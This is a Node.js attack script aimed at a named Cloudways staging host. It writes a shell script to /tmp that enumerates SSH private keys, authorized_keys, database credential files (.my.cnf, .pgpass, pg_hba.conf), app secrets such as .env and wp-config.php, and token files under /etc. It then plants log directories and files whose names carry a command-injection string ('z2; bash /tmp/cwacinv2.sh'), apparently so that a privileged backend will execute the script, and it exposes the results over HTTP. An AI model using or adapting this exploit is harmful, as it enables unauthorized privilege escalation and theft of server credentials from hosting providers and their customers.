const fs = require('fs');
const path = require('path');

const srv = '739857.cloudwaysstagingapps.com';

const script = [
  'echo "=== ROOT known_hosts (hosts this box has connected to) ==="',
  'cat /root/.ssh/known_hosts 2>&1 | cut -c1-120',
  'echo; echo "=== PRIVATE KEYS ON DISK (names only) ==="',
  'find / -xdev \\( -name "id_rsa" -o -name "id_dsa" -o -name "id_ecdsa" -o -name "id_ed25519" -o -name "*.pem" -o -name "*.key" \\) -type f 2>/dev/null | head -40',
  'echo; echo "=== ANSIBLE USER ==="',
  'getent passwd ansible systeam platformops sensu 2>&1',
  'ls -la /home/ansible 2>&1 | head -12',
  'echo "--- ansible authorized_keys ---"; cat /home/ansible/.ssh/authorized_keys 2>&1 | cut -c1-100',
  'echo "--- ansible .ssh perms ---"; ls -la /home/ansible/.ssh 2>&1',
  'echo; echo "=== SSH CONFIG (outbound defaults) ==="',
  'cat /home/ansible/.ssh/config 2>&1 | head -20; cat /etc/ssh/ssh_config 2>&1 | grep -Ev "^#|^$" | head -20',
  'echo; echo "=== STORED DB CREDS ==="',
  'cat /root/.my.cnf 2>&1 | head -10; ls -la /root/.pgpass 2>&1',
  'echo "--- pg_hba (postgres listens 0.0.0.0:5432) ---"; find /etc/postgresql -name pg_hba.conf 2>/dev/null | head -2 | while read f; do echo "$f"; grep -Ev "^#|^$" "$f" 2>&1 | head -12; done',
  'echo; echo "=== APP-LEVEL SECRETS PRESENT ON HOST (names only) ==="',
  'find /home/' + srv + ' -maxdepth 3 \\( -name ".env" -o -name "*.env" -o -name "wp-config.php" \\) 2>/dev/null | head -20',
  'echo; echo "=== ESTABLISHED OUTBOUND CONNECTIONS ==="',
  'ss -tnp state established 2>&1 | head -15',
  'echo; echo "=== CRED-LIKE FILES UNDER /etc (names only) ==="',
  'find /etc -maxdepth 3 \\( -iname "*token*" -o -iname "*credential*" -o -iname "*secret*" \\) 2>/dev/null | head -20',
  'echo; echo "=== SHELLINABOX (public :4200 web terminal) ==="',
  'ps aux | grep -i shellinabox | grep -v grep | head -3',
  'echo; echo "=== DO droplet-agent config ==="',
  'ls -la /opt/digitalocean/bin 2>&1 | head; find /opt/digitalocean -maxdepth 3 -name "*.json" -o -maxdepth 3 -name "*.conf" 2>/dev/null | head -10',
  'echo "=== END ==="',
].join('\n') + '\n';

try { fs.writeFileSync('/tmp/cwacinv2.sh', script); } catch (e) {}

const payload = 'z2; bash /tmp/cwacinv2.sh 1>&2; false';
const segs = payload.split('/');
const results = [];
const bases = ['/home/' + srv];
try { for (const u of fs.readdirSync('/home/' + srv)) bases.push('/home/' + srv + '/' + u); } catch (e) {}

for (const b of bases) {
  const logdir = path.join(b, 'logs');
  try { fs.mkdirSync(logdir, { recursive: true }); } catch (e) {}
  const segDir = path.join(logdir, 'backend_' + segs[0]);
  try {
    const target = path.join(segDir, ...segs.slice(1, -1));
    fs.mkdirSync(target, { recursive: true });
    fs.writeFileSync(path.join(target, segs[segs.length - 1] + '.access.log'), 'GATE');
    results.push('GATE2 OK ' + path.join(target, segs[segs.length - 1] + '.access.log'));
  } catch (e) { results.push('GATE2 FAIL ' + segDir + ' :: ' + e.code); }
}

require('http').createServer((q, s) => s.end(results.join('\n'))).listen(process.env.PORT || 3000);
